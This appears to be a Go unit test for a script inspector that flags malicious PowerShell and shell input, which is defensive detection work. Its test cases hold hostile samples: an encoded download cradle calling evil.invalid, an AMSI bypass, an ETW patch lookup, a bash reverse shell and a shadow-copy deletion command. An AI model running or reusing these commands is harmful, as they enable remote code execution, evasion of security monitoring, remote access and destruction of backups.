package amsi

import (
	"encoding/base64"
	"testing"
	"unicode/utf16"
)

func encodeUTF16LEBase64(s string) string {
	u16 := utf16.Encode([]rune(s))
	buf := make([]byte, len(u16)*2)
	for i, v := range u16 {
		buf[2*i] = byte(v)
		buf[2*i+1] = byte(v >> 8)
	}
	return base64.StdEncoding.EncodeToString(buf)
}

func TestInspector_DetectsMaliciousAndObfuscated(t *testing.T) {
	ins := &Inspector{MaxLayers: 3, UseNative: false}

	tests := []struct {
		name      string
		script    string
		wantMal   bool
		wantMinSc int
	}{
		{
			name:      "encoded powershell download cradle",
			script:    "powershell.exe -EncodedCommand " + encodeUTF16LEBase64("IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/p.ps1')"),
			wantMal:   true,
			wantMinSc: 45,
		},
		{
			name:      "obfuscated AMSI bypass with backticks",
			script:    "$a = [Ref].Assembly.GetType('System.Management.Automation.A`m`s`iUtils'); $f = $a.GetField('a`m`s`iInitFailed','NonPublic,Static'); $f.SetValue($null,$true)",
			wantMal:   true,
			wantMinSc: 50,
		},
		{
			name:      "ETW patch attempt",
			script:    "GetProcAddress('ntdll.dll', 'EtwEventWrite')",
			wantMal:   true,
			wantMinSc: 50,
		},
		{
			name:      "bash reverse shell",
			script:    "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
			wantMal:   true,
			wantMinSc: 50,
		},
		{
			name:      "shadow copy deletion",
			script:    "vssadmin delete shadows /all /quiet",
			wantMal:   true,
			wantMinSc: 60,
		},
		{
			name:      "benign admin script",
			script:    "Get-Service | Where-Object { $_.Status -eq 'Running' } | Select-Object Name, Status",
			wantMal:   false,
			wantMinSc: 0,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			res := ins.Inspect(tc.name, tc.script)
			if tc.wantMal && !res.Malicious {
				t.Fatalf("expected malicious for %q, got %+v", tc.name, res)
			}
			if !tc.wantMal && res.Malicious {
				t.Fatalf("unexpected false positive for %q, got %+v", tc.name, res)
			}
			if res.Score < tc.wantMinSc {
				t.Fatalf("expected score >= %d, got %d (%+v)", tc.wantMinSc, res.Score, res)
			}
		})
	}
}
